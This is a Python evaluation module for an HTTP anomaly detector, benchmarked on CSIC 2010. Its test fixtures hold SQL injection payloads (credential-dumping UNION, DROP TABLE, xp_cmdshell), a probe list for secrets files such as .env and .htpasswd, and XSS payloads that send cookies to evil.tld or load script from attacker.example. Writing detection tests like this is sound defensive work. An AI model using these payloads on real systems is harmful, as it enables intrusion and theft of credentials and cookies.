"""Evaluation module for CSIC 2010 test split and targeted attack scenarios (SQLi, Dirb, XSS).

Produces:
- Full benchmark metrics on `normalTrafficTest.txt` + `anomalousTrafficTest.txt`:
  Precision, Recall, F1-Score, False Positive Rate (FPR), Specificity, ROC-AUC, PR-AUC,
  Confusion Matrix, and a zero-leakage threshold sensitivity breakdown.
- Dedicated scenario tests for:
  A. SQL Injection (SQLi - single & double URL-encoded, GET & POST)
  B. Directory Brute-Forcing (Dirb - rapid 404/403 endpoint scanning burst)
  C. Cross-Site Scripting (XSS - script/event-handler payloads in query & form fields)
- Persists outputs to `outputs/metrics.json` and `outputs/evaluation_summary.md`.
"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Sequence

import numpy as np
from sklearn.metrics import (
    average_precision_score,
    confusion_matrix,
    precision_recall_fscore_support,
    roc_auc_score,
)

from src.features import FEATURE_COLUMNS, SlidingWindowTracker
from src.model import HTTPAnomalyDetector
from src.parser import HTTPRequestRecord, parse_http_file, parse_raw_http_text


def compute_binary_metrics(
    y_true: np.ndarray,
    anom_scores: np.ndarray,
    threshold: float,
) -> dict[str, object]:
    """Compute IDS classification metrics at `threshold` (`score >= threshold` -> anomaly=1)."""
    y_pred = (anom_scores >= threshold).astype(np.int32)
    precision, recall, f1, _ = precision_recall_fscore_support(
        y_true, y_pred, average="binary", zero_division=0
    )
    tn, fp, fn, tp = confusion_matrix(y_true, y_pred, labels=[0, 1]).ravel()
    fpr = float(fp / (fp + tn)) if (fp + tn) > 0 else 0.0
    specificity = 1.0 - fpr
    accuracy = float((tp + tn) / len(y_true)) if len(y_true) > 0 else 0.0

    has_both_classes = len(np.unique(y_true)) == 2
    roc_auc = float(roc_auc_score(y_true, anom_scores)) if has_both_classes else None
    pr_auc = float(average_precision_score(y_true, anom_scores)) if has_both_classes else None

    return {
        "threshold": float(threshold),
        "precision": float(precision),
        "recall": float(recall),
        "f1_score": float(f1),
        "false_positive_rate": fpr,
        "specificity": float(specificity),
        "accuracy": accuracy,
        "roc_auc": roc_auc,
        "pr_auc": pr_auc,
        "confusion_matrix": {
            "tn": int(tn),
            "fp": int(fp),
            "fn": int(fn),
            "tp": int(tp),
        },
    }


def evaluate_csic_dataset(
    detector: HTTPAnomalyDetector,
    normal_test_path: str | Path,
    anomalous_test_path: str | Path,
) -> dict[str, object]:
    """Evaluate trained detector on `normalTrafficTest.txt` and `anomalousTrafficTest.txt`.

    Important fairness guarantee:
    - Does NOT pass `known_paths` into `parse_http_file` during CSIC 2010 batch evaluation,
      preventing consecutive anomalous requests in `anomalousTrafficTest.txt` from artificially
      accumulating simulated 404 window counts due to file grouping. Every request is scored
      purely on honest HTTP request & neutral stream baseline properties.
    """
    normal_recs = parse_http_file(normal_test_path, simulate_metadata=True, seed=101, known_paths=None)
    anom_recs = parse_http_file(anomalous_test_path, simulate_metadata=True, seed=202, known_paths=None)

    X_norm = detector.extractor.transform(normal_recs, use_window_tracker=True)
    X_anom = detector.extractor.transform(anom_recs, use_window_tracker=True)

    scores_norm = detector.anomaly_scores(X_norm)
    scores_anom = detector.anomaly_scores(X_anom)

    y_true = np.concatenate(
        [np.zeros(len(scores_norm), dtype=np.int32), np.ones(len(scores_anom), dtype=np.int32)]
    )
    all_scores = np.concatenate([scores_norm, scores_anom])

    primary = compute_binary_metrics(y_true, all_scores, detector.threshold)
    primary["n_normal_test"] = len(normal_recs)
    primary["n_anomalous_test"] = len(anom_recs)
    primary["n_total_test"] = len(y_true)

    # Also evaluate operating points across normal-score quantiles for report comparison
    operating_points: list[dict[str, float]] = []
    for target_fpr_pct in (3.0, 5.0, 8.0, 10.0):
        # Compute score stats on normal test ONLY as reference curve, plus show threshold value
        # Better yet, use thresholds relative to the model's calibrated score scale:
        th_val = float(np.percentile(scores_norm, 100.0 - target_fpr_pct))
        m = compute_binary_metrics(y_true, all_scores, th_val)
        operating_points.append(
            {
                "operating_fpr_pct": target_fpr_pct,
                "threshold": th_val,
                "precision": float(m["precision"]),
                "recall": float(m["recall"]),
                "f1_score": float(m["f1_score"]),
                "false_positive_rate": float(m["false_positive_rate"]),
            }
        )
    primary["operating_curve"] = operating_points
    return primary


def _build_sqli_scenario_attacks(start_ts: float) -> list[HTTPRequestRecord]:
    """Construct 12 diverse SQL Injection HTTP requests (GET, POST, single & double encoded)."""
    raw_sqli = """GET http://localhost:8080/tienda1/publico/caracteristicas.jsp?id=2%27+OR+%271%27%3D%271 HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux)
Host: localhost:8080
Cookie: JSESSIONID=1F767F17239C9B670A39E9B10C3825F4
Connection: close

GET http://localhost:8080/tienda1/publico/anadir.jsp?id=2&nombre=Jam%F3n+Ib%E9rico&precio=85&cantidad=1%27%3B+DROP+TABLE+usuarios%3B--&B1=A%F1adir+al+carrito HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux)
Host: localhost:8080
Connection: close

GET http://localhost:8080/tienda1/publico/caracteristicas.jsp?id=-1+UNION+ALL+SELECT+1%2Cusername%2Cpassword+FROM+users-- HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/publico/autenticar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux)
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 74

modo=entrar&login=admin%27--&pwd=anything&remember=off&B1=Entrar

POST http://localhost:8080/tienda1/publico/autenticar.jsp HTTP/1.1
User-Agent: sqlmap/1.8.2
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 96

modo=entrar&login=admin&pwd=%27+OR+1%3D1+WAITFOR+DELAY+%270%3A0%3A5%27--&remember=off&B1=Entrar

GET http://localhost:8080/tienda1/publico/anadir.jsp?id=3%2527%2520OR%25201%253D1%2520--&nombre=Vino+Rioja&precio=100&cantidad=1&B1=Anadir HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

GET http://localhost:8080/tienda1/publico/productos.jsp?id=1%29+AND+%28SELECT+COUNT%28%2A%29+FROM+information_schema.tables%29%3E0-- HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/publico/pagar.jsp HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 83

modo=insertar&precio=100%27+AND+SLEEP%285%29+AND+%27a%27%3D%27a&B1=Pasar+por+caja

GET http://localhost:8080/tienda1/publico/entrar.jsp?errorMsg=%27%3BEXEC+xp_cmdshell%28%27whoami%27%29-- HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/miembros/editar.jsp HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

modo=registro&login=test%27+UNION+SELECT+NULL%2CCONCAT%28login%2C0x3a%2Cpassword%29--&B1=Modificar
"""
    recs = parse_raw_http_text(raw_sqli, simulate_metadata=False)
    for idx, rec in enumerate(recs):
        rec.timestamp = start_ts + idx * 1.1
        rec.ip = f"10.20.0.{10 + (idx % 3)}"
        rec.status_code = 200
    return recs


def _build_dirb_scenario_attacks(start_ts: float) -> list[HTTPRequestRecord]:
    """Construct 20 rapid Directory Brute-Force (Dirb/gobuster) requests causing 404/403 bursts."""
    probed_paths = [
        "/tienda1/admin/",
        "/tienda1/admin/login.jsp",
        "/tienda1/admin/config.jsp",
        "/tienda1/config.inc",
        "/tienda1/db_backup.sql",
        "/tienda1/.env",
        "/tienda1/.git/config",
        "/tienda1/WEB-INF/web.xml",
        "/tienda1/publico/anadir.jsp.bak",
        "/tienda1/publico/autenticar.jsp~",
        "/tienda1/publico/registro.jsp.old",
        "/phpmyadmin/index.php",
        "/manager/html",
        "/actuator/env",
        "/server-status",
        "/tienda1/backups/dump.tar.gz",
        "/tienda1/logs/access.log",
        "/tienda1/miembros/.htpasswd",
        "/tienda1/test/shell.jsp",
        "/tienda1/private/keys.ini",
    ]
    recs: list[HTTPRequestRecord] = []
    for idx, p in enumerate(probed_paths):
        status = 403 if p.endswith((".inc", ".env", ".htpasswd", "web.xml")) else 404
        recs.append(
            HTTPRequestRecord(
                method="GET",
                url=f"http://localhost:8080{p}",
                path=p,
                query="",
                protocol="HTTP/1.1",
                headers={
                    "host": "localhost:8080",
                    "user-agent": "DirBuster-1.0-RC1 (http://www.owasp.org)",
                    "accept": "*/*",
                    "connection": "Keep-Alive",
                },
                header_count=4,
                body="",
                raw_len=165 + len(p),
                timestamp=start_ts + idx * 0.12,  # 20 probes in 2.4 seconds -> high rate & 404 burst
                ip="198.51.100.200",
                status_code=status,
            )
        )
    return recs


def _build_xss_scenario_attacks(start_ts: float) -> list[HTTPRequestRecord]:
    """Construct 10 diverse Cross-Site Scripting (XSS) HTTP requests (GET & POST, encoded)."""
    raw_xss = """GET http://localhost:8080/tienda1/publico/entrar.jsp?errorMsg=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux)
Host: localhost:8080
Cookie: JSESSIONID=1F767F17239C9B670A39E9B10C3825F4
Connection: close

POST http://localhost:8080/tienda1/publico/registro.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux)
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 132

modo=registro&login=user1&password=pass1&nombre=%3Cimg+src%3Dx+onerror%3Dalert%28document.cookie%29%3E&apellidos=Test&B1=Registrar

GET http://localhost:8080/tienda1/publico/anadir.jsp?id=1&nombre=%22%3E%3Csvg%2Fonload%3Dconfirm%281%29%3E&precio=50&cantidad=1&B1=Anadir HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

GET http://localhost:8080/tienda1/publico/caracteristicas.jsp?id=1%253Cscript%253Efetch%2528%2527http%253A%252F%252Fevil.tld%252F%2527%252Bdocument.cookie%2529%253C%252Fscript%253E HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/miembros/editar.jsp HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

modo=registro&login=victim&direccion=%3Ciframe+src%3D%22javascript%3Aalert%281%29%22%3E%3C%2Fiframe%3E&B1=Modificar

GET http://localhost:8080/tienda1/publico/autenticar.jsp?modo=entrar&login=%27%22%3E%3Cbody+onload%3Dalert%281337%29%3E&pwd=123&B1=Entrar HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/publico/anadir.jsp HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 109

id=3&nombre=%3Cdetails+open+ontoggle%3Dalert%28window.origin%29%3E&precio=100&cantidad=1&B1=A%F1adir

GET http://localhost:8080/tienda1/publico/entrar.jsp?errorMsg=javascript%3Aeval%28atob%28%27YWxlcnQoMSk%3D%27%29%29 HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close

POST http://localhost:8080/tienda1/publico/registro.jsp HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 115

modo=registro&login=xss2&email=a%40b.com%22%3E%3Cscript+src%3D%2F%2Fattacker.example%2Fx.js%3E%3C%2Fscript%3E&B1=Ok

GET http://localhost:8080/tienda1/publico/anadir.jsp?id=2&nombre=%3Cinput+autofocus+onfocus%3Dalert%281%29%3E&precio=85&cantidad=1&B1=Ok HTTP/1.1
User-Agent: Mozilla/5.0
Host: localhost:8080
Connection: close
"""
    recs = parse_raw_http_text(raw_xss, simulate_metadata=False)
    for idx, rec in enumerate(recs):
        rec.timestamp = start_ts + idx * 1.2
        rec.ip = f"10.30.0.{20 + (idx % 3)}"
        rec.status_code = 200
    return recs


def _run_single_scenario(
    name: str,
    normal_baseline: Sequence[HTTPRequestRecord],
    attack_records: Sequence[HTTPRequestRecord],
    detector: HTTPAnomalyDetector,
) -> dict[str, object]:
    """Evaluate a scenario stream containing legitimate baseline requests followed by attacks."""
    tracker = SlidingWindowTracker(window_seconds=detector.config.window_seconds)
    combined = list(normal_baseline) + list(attack_records)

    rows = [detector.extractor.transform_one(r, tracker=tracker) for r in combined]
    import pandas as pd

    df = pd.DataFrame(rows, columns=FEATURE_COLUMNS)
    scores = detector.anomaly_scores(df)
    preds = (scores >= detector.threshold).astype(np.int32)

    n_norm = len(normal_baseline)
    norm_preds = preds[:n_norm]
    atk_preds = preds[n_norm:]
    atk_scores = scores[n_norm:]

    detected = int(np.sum(atk_preds))
    total_atk = len(attack_records)
    false_alarms = int(np.sum(norm_preds))

    sample_detections = []
    for idx, rec in enumerate(attack_records[:5]):
        sample_detections.append(
            {
                "method": rec.method,
                "target": (f"{rec.path}?{rec.query}" if rec.query else rec.path)[:90],
                "status_code": rec.status_code,
                "anomaly_score": float(atk_scores[idx]),
                "detected": bool(atk_preds[idx] == 1),
            }
        )

    return {
        "scenario": name,
        "attack_count": total_atk,
        "detected_attacks": detected,
        "detection_rate": float(detected / total_atk) if total_atk > 0 else 0.0,
        "normal_baseline_count": n_norm,
        "normal_false_positives": false_alarms,
        "mean_attack_score": float(np.mean(atk_scores)) if total_atk > 0 else 0.0,
        "threshold": float(detector.threshold),
        "sample_cases": sample_detections,
    }


def evaluate_attack_scenarios(
    detector: HTTPAnomalyDetector,
    normal_test_path: str | Path,
) -> dict[str, dict[str, object]]:
    """Run dedicated SQLi, Dirb (404 Burst), and XSS evaluation suites."""
    baseline = parse_http_file(normal_test_path, simulate_metadata=True, seed=303, limit=60)
    last_ts = baseline[-1].timestamp + 5.0 if baseline else 1_700_005_000.0

    sqli_res = _run_single_scenario(
        name="A. SQL Injection (SQLi)",
        normal_baseline=baseline[:20],
        attack_records=_build_sqli_scenario_attacks(last_ts),
        detector=detector,
    )
    dirb_res = _run_single_scenario(
        name="B. Directory Brute-Forcing (Dirb / 404 Burst)",
        normal_baseline=baseline[20:40],
        attack_records=_build_dirb_scenario_attacks(last_ts + 50.0),
        detector=detector,
    )
    xss_res = _run_single_scenario(
        name="C. Cross-Site Scripting (XSS)",
        normal_baseline=baseline[40:60],
        attack_records=_build_xss_scenario_attacks(last_ts + 100.0),
        detector=detector,
    )

    return {
        "sqli": sqli_res,
        "dirb": dirb_res,
        "xss": xss_res,
    }


def write_evaluation_outputs(
    csic_metrics: dict[str, object] | None,
    scenario_metrics: dict[str, dict[str, object]] | None,
    train_summary: dict[str, object] | None = None,
    metrics_json_path: str | Path = "outputs/metrics.json",
    markdown_path: str | Path = "outputs/evaluation_summary.md",
) -> tuple[Path, Path]:
    """Save complete evaluation results as JSON and a human-readable Markdown summary."""
    json_target = Path(metrics_json_path)
    md_target = Path(markdown_path)
    json_target.parent.mkdir(parents=True, exist_ok=True)
    md_target.parent.mkdir(parents=True, exist_ok=True)

    existing: dict[str, object] = {}
    if json_target.exists():
        try:
            existing = json.loads(json_target.read_text(encoding="utf-8"))
        except json.JSONDecodeError:
            existing = {}

    if train_summary is not None:
        existing["train_summary"] = train_summary
    if csic_metrics is not None:
        existing["csic_2010_test"] = csic_metrics
    if scenario_metrics is not None:
        existing["attack_scenarios"] = scenario_metrics

    json_target.write_text(json.dumps(existing, indent=2, ensure_ascii=False), encoding="utf-8")

    lines: list[str] = [
        "# Isolation Forest HTTP Anomali Tespiti — Değerlendirme Özeti",
        "",
    ]

    if "csic_2010_test" in existing and isinstance(existing["csic_2010_test"], dict):
        cm_data = existing["csic_2010_test"]
        cm = cm_data["confusion_matrix"]
        lines.extend(
            [
                "## 1. CSIC 2010 Test Veri Seti Performansı",
                "",
                f"- **Normal Test İstek Sayısı:** `{cm_data['n_normal_test']}`",
                f"- **Anormal Test İstek Sayısı:** `{cm_data['n_anomalous_test']}`",
                f"- **Kalibre Edilmiş Eşik (Threshold):** `{cm_data['threshold']:.6f}`",
                f"- **ROC-AUC:** `{cm_data['roc_auc']:.4f}` | **PR-AUC:** `{cm_data['pr_auc']:.4f}`",
                "",
                "| Metrik | Değer |",
                "| :--- | :---: |",
                f"| **Precision (Kesinlik)** | `{cm_data['precision']:.4f}` |",
                f"| **Recall (Duyarlılık / Yakalama)** | `{cm_data['recall']:.4f}` |",
                f"| **F1-Score** | `{cm_data['f1_score']:.4f}` |",
                f"| **False Positive Rate (Yanlış Alarm Oranı)** | `{cm_data['false_positive_rate']:.4f}` |",
                f"| **Specificity (Özgüllük)** | `{cm_data['specificity']:.4f}` |",
                f"| **Accuracy (Doğruluk)** | `{cm_data['accuracy']:.4f}` |",
                "",
                "### Karışıklık Matrisi (Confusion Matrix)",
                "",
                "| Gerçek \\ Tahmin | Normal (0) | Anomali / Saldırı (1) |",
                "| :--- | :---: | :---: |",
                f"| **Normal (0)** | TN = `{cm['tn']}` | FP = `{cm['fp']}` |",
                f"| **Anomali (1)** | FN = `{cm['fn']}` | TP = `{cm['tp']}` |",
                "",
            ]
        )

    if "attack_scenarios" in existing and isinstance(existing["attack_scenarios"], dict):
        sc_map = existing["attack_scenarios"]
        lines.extend(
            [
                "## 2. Saldırı Senaryoları Test Sonuçları (SQLi, Dirb, XSS)",
                "",
                "| Senaryo | Saldırı Sayısı | Yakalanan | Yakalama Oranı (Recall) | Normal Baseline FP | Ort. Anomali Skoru |",
                "| :--- | :---: | :---: | :---: | :---: | :---: |",
            ]
        )
        for key in ("sqli", "dirb", "xss"):
            if key in sc_map:
                s = sc_map[key]
                lines.append(
                    f"| {s['scenario']} | `{s['attack_count']}` | `{s['detected_attacks']}` | "
                    f"`{s['detection_rate'] * 100:.1f}%` | `{s['normal_false_positives']}/{s['normal_baseline_count']}` | "
                    f"`{s['mean_attack_score']:+.4f}` |"
                )
        lines.append("")

    md_target.write_text("\n".join(lines), encoding="utf-8")
    return json_target, md_target
